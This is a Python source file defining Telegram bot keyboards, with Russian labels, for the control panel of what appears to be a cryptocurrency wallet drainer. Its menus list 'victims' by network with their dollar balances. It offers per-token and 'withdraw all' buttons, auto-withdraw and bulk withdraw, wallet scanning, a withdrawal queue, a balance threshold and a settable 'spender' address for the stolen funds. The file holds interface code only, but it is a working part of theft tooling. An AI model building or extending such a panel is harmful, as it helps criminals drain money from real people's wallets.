# bot/keyboards.py (полная замена)
from aiogram.types import InlineKeyboardMarkup, InlineKeyboardButton
from config import NETWORKS

def main_menu():
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="📊 Дашборд", callback_data="dash")],
        [InlineKeyboardButton(text="👤 Жертвы", callback_data="victims:all"),
         InlineKeyboardButton(text="🌐 Сети", callback_data="networks")],
        [InlineKeyboardButton(text="⚡ Авто-вывод", callback_data="autowithdraw"),
         InlineKeyboardButton(text="🔎 Сканировать", callback_data="scan")],
        [InlineKeyboardButton(text="💰 Адрес вывода", callback_data="spender"),
         InlineKeyboardButton(text="📦 Массовый вывод", callback_data="bulk")],
        [InlineKeyboardButton(text="⏳ Очередь", callback_data="queue"),
         InlineKeyboardButton(text="📜 Логи", callback_data="logs")],
        [InlineKeyboardButton(text="⚙️ Настройки", callback_data="settings"),
         InlineKeyboardButton(text="❓ Помощь", callback_data="help")],
    ])

def networks_kb():
    rows, items = [], list(NETWORKS.items())
    for i in range(0, len(items), 2):
        rows.append([InlineKeyboardButton(text=name, callback_data=f"victims:{cid}")
                     for cid, name in items[i:i+2]])
    rows.append([InlineKeyboardButton(text="◀️ Назад", callback_data="menu")])
    return InlineKeyboardMarkup(inline_keyboard=rows)

def victims_kb(rows, chain_id):
    kb = []
    for r in rows:
        short = f"{r['address'][:6]}…{r['address'][-4:]}"
        kb.append([InlineKeyboardButton(
            text=f"{short} · ${float(r['balance_usd']):,.0f} · {r['status']}",
            callback_data=f"victim:{r['id']}")])
    kb.append([InlineKeyboardButton(text="🌐 Сети" if chain_id=="all" else "◀️ Сети", callback_data="networks"),
               InlineKeyboardButton(text="🏠 Меню", callback_data="menu")])
    return InlineKeyboardMarkup(inline_keyboard=kb)

def victim_kb(vid, assets, chain_id):
    kb = []
    for a in assets[:10]:
        kb.append([InlineKeyboardButton(
            text=f"💸 {a['symbol']} ({float(a['amount']):,.4f})",
            callback_data=f"withdraw:{vid}:{a['symbol']}")])
    kb.append([InlineKeyboardButton(text="🚀 Вывести всё", callback_data=f"withdraw_all:{vid}")])
    kb.append([InlineKeyboardButton(text="🔄 Обновить", callback_data=f"victim:{vid}"),
               InlineKeyboardButton(text="◀️ Назад", callback_data=f"victims:{chain_id}")])
    return InlineKeyboardMarkup(inline_keyboard=kb)

def back_menu():
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="🏠 Меню", callback_data="menu")]
    ])

def settings_kb():
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="🖊 Сменить адрес вывода", callback_data="set_spender")],
        [InlineKeyboardButton(text="🎚 Порог баланса", callback_data="set_threshold")],
        [InlineKeyboardButton(text="⏸ Пауза / ▶️ Пуск", callback_data="pause_worker")],
        [InlineKeyboardButton(text="◀️ Назад", callback_data="menu")],
    ])

def queue_kb(items):
    rows = []
    for q in items[:12]:
        short = f"{q['address'][:6]}…{q['address'][-4:]}"
        rows.append([InlineKeyboardButton(
            text=f"#{q['id']} · {short} · {q['action']} · {q['status']}",
            callback_data=f"queue_item:{q['id']}")])
    rows.append([InlineKeyboardButton(text="🏠 Меню", callback_data="menu")])
    return InlineKeyboardMarkup(inline_keyboard=rows)

def help_kb():
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="🏠 Меню", callback_data="menu")]
    ])

def confirm_bulk_kb(vid, symbols):
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="✅ Подтвердить", callback_data=f"confirm_bulk:{vid}")],
        [InlineKeyboardButton(text="❌ Отмена", callback_data=f"victim:{vid}")]
    ])
